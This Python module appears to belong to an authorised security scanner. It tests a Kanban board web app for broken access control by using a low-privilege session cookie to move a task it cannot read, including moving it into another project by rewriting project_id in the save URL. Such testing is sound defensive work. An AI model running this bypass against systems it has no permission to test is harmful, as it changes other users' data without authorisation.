import html
import os
import re

import requests

from ..scope import check_scope

TIMEOUT = 10


def _cookies():
    sid = os.getenv("KB_SID")
    if not sid:
        raise RuntimeError("KB_SID not set. Put the low-privilege user's session cookie in .env.")
    return {"KB_SID": sid}


def _move_task(base_url, cookies, task_id, project_id, column_id, swimlane_id):
    board = requests.get(f"{base_url}/board/1", cookies=cookies, allow_redirects=False, timeout=TIMEOUT)
    match = re.search(r'data-save-url="([^"]+)"', board.text)
    if not match:
        raise RuntimeError("Could not read a save URL from the board. Is the session valid?")
    save_url = html.unescape(match.group(1))
    save_url = re.sub(r"project_id=\d+", f"project_id={project_id}", save_url)
    payload = {"task_id": task_id, "column_id": column_id, "swimlane_id": swimlane_id, "position": 1}
    headers = {"X-Requested-With": "XMLHttpRequest"}
    resp = requests.post(base_url + save_url, cookies=cookies, json=payload, headers=headers, allow_redirects=False, timeout=TIMEOUT)
    return resp.status_code


def check(base_url, target_task=3):
    check_scope(base_url)
    cookies = _cookies()
    read = requests.get(f"{base_url}/task/{target_task}", cookies=cookies, allow_redirects=False, timeout=TIMEOUT)
    write_status = _move_task(base_url, cookies, target_task, 1, 1, 1)
    cross_status = _move_task(base_url, cookies, target_task, 2, 5, 2)
    vulnerable = write_status in (200, 201) and read.status_code == 403
    return read.status_code, write_status, cross_status, vulnerable
